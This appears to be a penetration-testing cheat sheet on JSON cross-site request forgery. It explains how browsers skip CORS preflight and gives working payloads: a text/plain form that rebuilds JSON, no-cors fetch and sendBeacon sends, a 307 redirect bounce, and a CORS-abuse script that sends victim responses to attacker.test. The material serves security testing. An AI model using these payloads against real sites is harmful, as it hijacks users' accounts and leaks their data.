# Content-Type & JSON CSRF

Modern APIs take JSON bodies and often rely on the browser's **CORS preflight** as
an accidental CSRF defense: a cross-origin request with `Content-Type:
application/json` triggers an `OPTIONS` preflight, and if the server doesn't answer
it, the real request never fires. This file is how to send the body the server
wants **without** tripping preflight — and when you genuinely can't.

---

## The simple-request rules (why preflight is the real gate)

A cross-origin request is a **"simple request"** (no preflight, fires immediately
with cookies) **only if** every condition holds:

- Method is `GET`, `HEAD`, or `POST`.
- The only author-set headers are CORS-safelisted: `Accept`, `Accept-Language`,
  `Content-Language`, `Content-Type` (+ a few others).
- `Content-Type` is **one of exactly three**:
  `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`.
- No `ReadableStream` body, no non-standard event listeners.

⚑ **Consequence:** you can send a credentialed cross-site POST with a body, as long
as the content-type is one of those three. `application/json` is **not** on the
list → setting it forces a preflight. So the whole game is: **deliver a
JSON-looking body under a simple content-type**, and hope the server parses it.

A **form** can only ever produce those three content-types (via `enctype`); a
**`fetch`/`XHR`** can set `text/plain` etc. and stay simple, but setting
`application/json` makes it non-simple.

---

## §1 — `text/plain` enctype → JSON body ★

An HTML form with `enctype="text/plain"` sends `name=value` pairs joined by
`\r\n`, with **no URL-encoding**. Craft a single input whose `name` + `value`
reassemble into valid JSON. The form's trailing `=` (between name and value) must
land somewhere harmless.

```html
<form action="https://‹target›/api/profile" method="POST" enctype="text/plain">
  <input name='{"email":"‹attacker›@evil.test","padding":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```
Body actually sent:
```
{"email":"‹attacker›@evil.test","padding":"="}
```
The `=` becomes the value of the throwaway `padding` key. If the server's JSON
parser ignores content-type (or accepts `text/plain`), the action fires.

- ⚑ If the JSON must **end** cleanly, put the `=` in a trailing dummy string key as
  above. For nested structures, keep the whole JSON in the `name` and a closing
  fragment in the `value`.
- ⚑ Numbers/booleans: `{"amount":1000,"x":"` / `"}` → `{"amount":1000,"x":"="}`.

## §2 — Server ignores content-type

Many frameworks parse the body as JSON **regardless** of the `Content-Type`. Test by
sending the raw JSON with a simple content-type:

```js
fetch('https://‹target›/api/profile',{
  method:'POST', credentials:'include', mode:'no-cors',
  headers:{'Content-Type':'text/plain'},     // or application/x-www-form-urlencoded
  body:'{"email":"‹attacker›@evil.test"}'});
```
If it works, you don't even need the form trick — any §A vector delivers it.

## §3 — Multipart JSON

`enctype="multipart/form-data"` is simple-request-safe. Some backends read a part's
raw body as JSON, or the endpoint genuinely wants multipart (file + fields).

```html
<form action="https://‹target›/api" method="POST" enctype="multipart/form-data">
  <input name='json' value='{"email":"‹attacker›@evil.test"}'>
</form>
```
Or forge a file upload by scripting a `FormData` with a `Blob` file part (see `09`).

## §4 — `no-cors` fetch (blind simple send)

`mode:'no-cors'` lets the credentialed request fire cross-origin for simple
content-types; you **cannot read** the opaque response, but for a blind state change
you don't need to. Use it when you want `fetch` ergonomics over a form.

```js
fetch('https://‹target›/api',{method:'POST',credentials:'include',mode:'no-cors',
  headers:{'Content-Type':'text/plain'},body:'{"x":1}'});
```

## §5 — `sendBeacon` with a typed `Blob`

`navigator.sendBeacon(url, blob)` posts credentialed, no preflight, survives unload.
Control the content-type via the `Blob`:
```js
navigator.sendBeacon('https://‹target›/api',
  new Blob(['{"email":"‹attacker›@evil.test"}'],{type:'text/plain'}));
```
⚑ `sendBeacon` with a plain string defaults to `text/plain`; with
`FormData` it sends `multipart/form-data`. Both stay simple.

## §6 — 307 / 308 redirect: preserve method **and** body ★

A `307`/`308` response **re-issues the same method and body** to the `Location`.
Point a simple cross-origin request at **your** server, answer `307` to the target:

```
Attacker server:
  POST /bounce  →  HTTP/1.1 307 Temporary Redirect
                   Location: https://‹target›/api/profile
```
```js
// victim's browser: simple POST to attacker, replayed to target with cookies
fetch('https://attacker.test/bounce',{method:'POST',credentials:'include',
  mode:'no-cors',headers:{'Content-Type':'text/plain'},
  body:'{"email":"‹attacker›@evil.test"}'});
```
- **Why bother:** lets you stage/aim a preserved POST body at a POST-only endpoint,
  launder the Origin (the replayed request's `Origin` may be `null`/your origin,
  useful with `07`), or reach an endpoint only after an intermediate hop.
- ⚑ The content-type is still whatever the **first** request set — 307 does **not**
  let you smuggle `application/json` (that would have preflighted the first hop). It
  preserves the simple body you already had.
- ⚑ Flash-based 307 JSON CSRF (arbitrary content-type via SWF) is **dead** (Flash
  EOL). Know it only for legacy writeups.

## §7 — Content-type string-check bypasses (server-side)

When the server does a naive `Content-Type` **string** check (not a real parse):

- `text/plain; application/json` or `application/json;charset=utf-8;x=text/plain` —
  may satisfy a `contains("json")` check.
- Case/padding: `Application/Json`, extra spaces, duplicated params.
- ⚑ **Caveat:** these matter for the *server's* accept logic. If you must set
  `application/json` on the wire via fetch, the **browser preflights** first — so
  pair a server that accepts a simple content-type with a body the parser reads as
  JSON (§1/§2). The string-check trick is for servers that insist on seeing "json"
  *in* the header while still parsing a simple-typed body.

## §8 — When JSON CSRF is genuinely blocked

Report it as **defended** (and pivot) when **all** hold:
- Server **strictly** requires `Content-Type: application/json` (rejects
  text/plain/form/multipart), **and**
- It answers CORS preflight restrictively (no wildcard-with-credentials, no reflected
  origin), **and**
- There's no `text/plain`/form parsing fallback.

Then the only paths are **same-origin XSS** (sets `application/json` freely) or a
**CORS misconfiguration** (§9).

## §9 — CORS-enabled CSRF (defeats JSON + token together)

If the target replies `Access-Control-Allow-Origin: ‹your-origin›` **and**
`Access-Control-Allow-Credentials: true`, attacker JS can:
- send a credentialed `application/json` request (preflight is allowed) → **perform**
  the JSON action, **and**
- **read** the response → lift the CSRF token / confirm the change.

```js
fetch('https://‹target›/api/profile',{method:'POST',credentials:'include',
  headers:{'Content-Type':'application/json'},
  body:'{"email":"‹attacker›@evil.test"}'})
 .then(r=>r.text()).then(t=>navigator.sendBeacon('https://attacker.test/log',t));
```
This is the cleanest defeat of a "JSON + custom-header + token" design — the CORS
bug hands you everything. See the `cors` skill when built.

---

## Quick picker

| Server wants… | Simplest cross-site send |
|---|---|
| form body | auto-submit form (`09`) |
| JSON, ignores content-type | `text/plain` fetch / form (`§1`,`§2`) |
| JSON, parses `text/plain` body | `text/plain` enctype form (`§1`) |
| JSON, needs "json" in header string | content-type padding + simple body (`§7`) |
| JSON, strict + preflighted | **blocked** → XSS or CORS (`§8`,`§9`) |
| multipart / file | multipart form / scripted `FormData` (`§3`,`09`) |
| POST-only, preserve body via hop | 307 redirect (`§6`) |
| fire-and-forget on unload | `sendBeacon` (`§5`) |
